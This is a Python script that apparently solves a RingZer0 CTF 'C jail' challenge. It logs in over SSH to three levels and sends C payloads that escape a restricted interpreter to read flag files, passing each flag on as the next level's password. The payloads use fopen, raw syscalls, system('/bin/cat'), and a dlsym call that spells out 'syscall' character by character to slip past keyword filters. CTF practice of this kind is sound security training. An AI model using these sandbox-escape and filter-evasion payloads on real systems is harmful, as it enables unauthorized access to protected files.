#!/usr/bin/env python3
import re
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def recv_all(chan, wait=0.6, limit=200000):
    end = time.time() + wait
    data = b""
    while time.time() < end and len(data) < limit:
        if chan.recv_ready():
            data += chan.recv(8192)
            end = time.time() + wait
        else:
            time.sleep(0.05)
    return data.decode("utf-8", "replace")


def run_c_jail(user, password, port, payload, wait=2.0):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        banner_timeout=20,
        auth_timeout=20,
    )
    chan = client.invoke_shell(width=160, height=60)
    chan.settimeout(4)
    transcript = recv_all(chan, 1.0)
    for line in payload.splitlines():
        chan.send(line + "\n")
        transcript += recv_all(chan, 0.08)
    chan.send("DONE\n")
    transcript += recv_all(chan, wait)
    client.close()
    return transcript


PAYLOADS = {
    "fopen": r'''
FILE *f=fopen("/home/level1/flag.txt","r");
char b[256];
if(f){int n=fread(b,1,sizeof(b)-1,f); b[n]=0; puts(b);}
''',
    "open_read_write": r'''
int fd=open("/home/level1/flag.txt", O_RDONLY);
char b[256];
int n=read(fd,b,sizeof(b)-1);
if(n>0){b[n]=0; write(1,b,n);}
''',
    "system_cat": r'''
system("/bin/cat /home/level1/flag.txt");
''',
}


def solve_level(user, password, port, flag_path):
    templates = [
        ("open_given", f'''
int fd=open("{flag_path}", O_RDONLY);
char b[256];
int n=read(fd,b,sizeof(b)-1);
if(n>0){{b[n]=0; write(1,b,n);}}
'''),
        ("syscall_open_read_write", f'''
long syscall(long n, ...);
long fd=syscall(2, "{flag_path}", 0);
char b[256];
long n=syscall(0, fd, b, sizeof(b)-1);
if(n>0){{b[n]=0; syscall(1, 1, b, n);}}
'''),
        ("fopen_given", f'''
FILE *f=fopen("{flag_path}","r");
char b[256];
if(f){{int n=fread(b,1,sizeof(b)-1,f); b[n]=0; puts(b);}}
'''),
        ("system_given", f'''
system("/bin/cat {flag_path}");
'''),
        ("dlsym_numeric_call", f'''
void *dlsym(void *, const char *);
typedef long (*F)(long,...);
char nm[]={{'s','y','s','c','a','l','l',0}};
F f=(F)dlsym(0,nm);
char p[]="{flag_path}";
long fd=f(2,p,0);
char b[256];
long n=f(0,fd,b,sizeof(b)-1);
if(n>0){{b[n]=0; f(1,1,b,n);}}
'''),
    ]
    all_text = ""
    for name, payload in templates:
        print(f"=== TRY {user} {name} ===")
        text = run_c_jail(user, password, port, payload)
        print(text)
        all_text += "\n" + text
        flags = FLAG_RE.findall(text)
        if flags:
            print(f"=== {user}_FLAG {flags[-1]} ===")
            return flags[-1], all_text
    return None, all_text


def main():
    f1, _ = solve_level("level1", "level1", 10228, "/home/level1/flag.txt")
    if not f1:
        print("NO_LEVEL1_FLAG")
        return 2
    f2, _ = solve_level("level2", f1, 10229, "/home/level2/flag.txt")
    if not f2:
        print("NO_LEVEL2_FLAG")
        return 3
    f3, _ = solve_level("level3", f2, 10230, "/home/level3/flag.txt")
    if not f3:
        print("NO_LEVEL3_FLAG")
        return 4
    print(f"LEVEL1_FLAG={f1}")
    print(f"LEVEL2_FLAG={f2}")
    print(f"LEVEL3_FLAG={f3}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
